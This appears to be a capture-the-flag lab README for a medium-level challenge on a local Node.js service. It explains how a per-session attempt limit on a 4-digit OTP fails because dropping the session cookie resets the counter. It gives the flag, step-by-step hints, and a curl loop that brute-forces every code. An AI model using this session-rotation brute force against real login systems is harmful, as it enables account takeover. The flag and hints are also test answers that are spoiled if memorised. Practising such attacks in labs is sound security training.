# OTP Brute Force — Medium (Rotate Sessions)
**Port:** 10102 | **Stack:** Node.js

## Real-World Context
Per-session limit (10 attempts) sounds reasonable. But sessions are free to create — drop your cookie, get a new session with a fresh counter.

## Objective
A 4-digit OTP is issued. 10 attempts per session. Bypass by rotating session cookies.
Flag: `FLAG{otp_bruteforce_medium_ok}`

## Hints
1. Exhaust 10 attempts with your current session — you'll be blocked.
2. Remove the `sess` cookie entirely. The server auto-creates a new session with a fresh counter.
3. Get 10 more guesses. Repeat until you hit the code.

## Curl Hints
```bash
# Login to get OTP issued
curl -c cookies.txt -X POST http://localhost:10102/login -d "username=jdoe&password=letmein"

# Rotate session on each guess (don't send cookie = fresh session)
for code in $(seq -w 0 9999); do
  r=$(curl -s -X POST http://localhost:10102/verify-otp -d "username=jdoe&otp=$code")
  echo "$r" | grep -q FLAG && echo "HIT: $code" && break
done
```
